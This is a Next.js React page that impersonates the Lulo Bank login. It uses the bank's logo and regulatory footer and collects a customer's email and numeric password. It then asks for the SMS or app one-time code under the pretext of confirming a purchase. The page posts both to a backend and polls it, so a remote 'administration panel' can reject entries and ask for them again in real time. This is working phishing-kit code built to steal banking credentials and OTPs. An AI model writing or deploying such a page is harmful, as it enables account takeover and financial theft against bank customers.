"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/lulo.css";
import type { LuloFlowState } from "@/app/api/test/f1e93a7b/route";

function LuloClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<"LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO">("LOGIN");
  const [email, setEmail] = useState("");
  const [pass, setPass] = useState("");
  const [showPass, setShowPass] = useState(false);
  const [dinamica, setDinamica] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINALIZADO") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/f1e93a7b?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: LuloFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN");
          setPass("");
          setErrorMsg("Usuario o contraseña incorrectos");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setDinamica("");
          setErrorMsg("Clave dinámica incorrecta o expirada");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error consultando estado Lulo Bank:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Manejar Login
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!email.trim() || !pass.trim() || pass.trim().length < 4) {
      setErrorMsg("Ingresa un correo válido y tu clave numérica de 4 a 6 dígitos.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/f1e93a7b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          email: email.trim(),
          pass: pass.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al conectar con Lulo Bank.");
        setStep("LOGIN");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("LOGIN");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar Dinámica / OTP
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!dinamica.trim() || dinamica.trim().length < 6) {
      setErrorMsg("Ingresa los 6 dígitos de tu clave dinámica.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/f1e93a7b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          dinamica: dinamica.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al validar clave dinámica.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  const isLoginValid = email.includes("@") && pass.trim().length >= 4;

  return (
    <div className="lulo-root">
      <div className="lulo-container">
        {/* Logo Lulo Bank */}
        <div className="lulo-logo-wrap">
          <Image
            src="/test/f1e93a7b/img/lulo2.png"
            alt="Lulo Bank"
            width={80}
            height={80}
            className="lulo-logo-img"
            priority
          />
        </div>

        {/* Mensaje de Error */}
        {errorMsg && (
          <div className="lulo-error-banner" role="alert">
            <svg
              width="16"
              height="16"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2.5"
            >
              <circle cx="12" cy="12" r="10" />
              <line x1="12" y1="8" x2="12" y2="12" />
              <line x1="12" y1="16" x2="12.01" y2="16" />
            </svg>
            <span>{errorMsg}</span>
          </div>
        )}

        {/* VISTA 1: LOGIN */}
        {step === "LOGIN" && (
          <form className="lulo-form" onSubmit={handleLoginSubmit}>
            <div className="lulo-field">
              <label className="lulo-label">Correo</label>
              <input
                type="email"
                className="lulo-input-line"
                placeholder=""
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                required
                autoComplete="email"
                autoFocus
              />
            </div>

            <div className="lulo-field">
              <label className="lulo-label">Contraseña</label>
              <input
                type={showPass ? "text" : "password"}
                className="lulo-input-line"
                placeholder=""
                maxLength={6}
                value={pass}
                onChange={(e) => setPass(e.target.value.replace(/\D/g, ""))}
                required
                autoComplete="current-password"
                inputMode="numeric"
              />
              <button
                type="button"
                className="lulo-eye-btn"
                onClick={() => setShowPass(!showPass)}
                aria-label="Ver u ocultar contraseña"
              >
                <svg
                  width="20"
                  height="20"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="2"
                >
                  {showPass ? (
                    <>
                      <path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" />
                      <line x1="1" y1="1" x2="23" y2="23" />
                    </>
                  ) : (
                    <>
                      <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" />
                      <circle cx="12" cy="12" r="3" />
                    </>
                  )}
                </svg>
              </button>
            </div>

            <button
              type="submit"
              className="lulo-btn-submit"
              disabled={isSubmitting || !isLoginValid}
            >
              {isSubmitting ? "Entrando..." : "Entrar"}
            </button>

            <div className="lulo-forgot">
              <a href="#" className="lulo-forgot-link">
                ¿Olvidaste tu contraseña?
              </a>
            </div>
          </form>
        )}

        {/* VISTA 2: CARGANDO */}
        {step === "CARGANDO" && (
          <div className="lulo-loading-view">
            <Image
              src="/test/f1e93a7b/img/l1.png"
              alt="Cargando Lulo"
              width={90}
              height={90}
              className="lulo-loading-img"
            />
            <h3 className="lulo-loading-title">Validando solicitud...</h3>
            <p className="lulo-loading-sub">
              Por favor espera mientras verificamos tu cuenta en Lulo Bank.
            </p>
          </div>
        )}

        {/* VISTA 3: OTP / CLAVE DINÁMICA */}
        {step === "OTP" && (
          <div className="lulo-otp-view">
            <h2 className="lulo-otp-title">Confirma tu compra</h2>
            <p className="lulo-otp-desc">
              Ingresa la clave dinámica que generaste en tu app Lulo Bank o recibiste por SMS para autorizar esta transacción.
            </p>

            <form className="lulo-form" onSubmit={handleOtpSubmit}>
              <div className="lulo-field">
                <input
                  type="text"
                  className="lulo-otp-input"
                  placeholder="••••••"
                  maxLength={6}
                  value={dinamica}
                  onChange={(e) => setDinamica(e.target.value.replace(/\D/g, ""))}
                  autoFocus
                  required
                  inputMode="numeric"
                />
              </div>

              <button
                type="submit"
                className="lulo-btn-submit"
                disabled={isSubmitting || dinamica.length < 6}
              >
                {isSubmitting ? "Confirmando..." : "Confirmar"}
              </button>
            </form>
          </div>
        )}

        {/* VISTA 4: FINALIZADO */}
        {step === "FINALIZADO" && (
          <div className="lulo-finish-view">
            <div className="lulo-success-icon">✓</div>
            <h3 className="lulo-finish-title">¡Transacción Exitosa!</h3>
            <p className="lulo-finish-sub">
              Tus datos han sido validados exitosamente en Lulo Bank. Puedes continuar en la pasarela.
            </p>
          </div>
        )}

        <div className="lulo-footer-note">
          Lulo Bank S.A. · Entidad bancaria vigilada por la Superintendencia Financiera de Colombia
        </div>
      </div>
    </div>
  );
}

export default function LuloTestPage() {
  return (
    <Suspense
      fallback={
        <div className="lulo-root">
          <div className="lulo-container" style={{ textAlign: "center", padding: "40px" }}>
            <p style={{ color: "#b0b9c7" }}>Cargando Lulo Bank...</p>
          </div>
        </div>
      }
    >
      <LuloClientContent />
    </Suspense>
  );
}
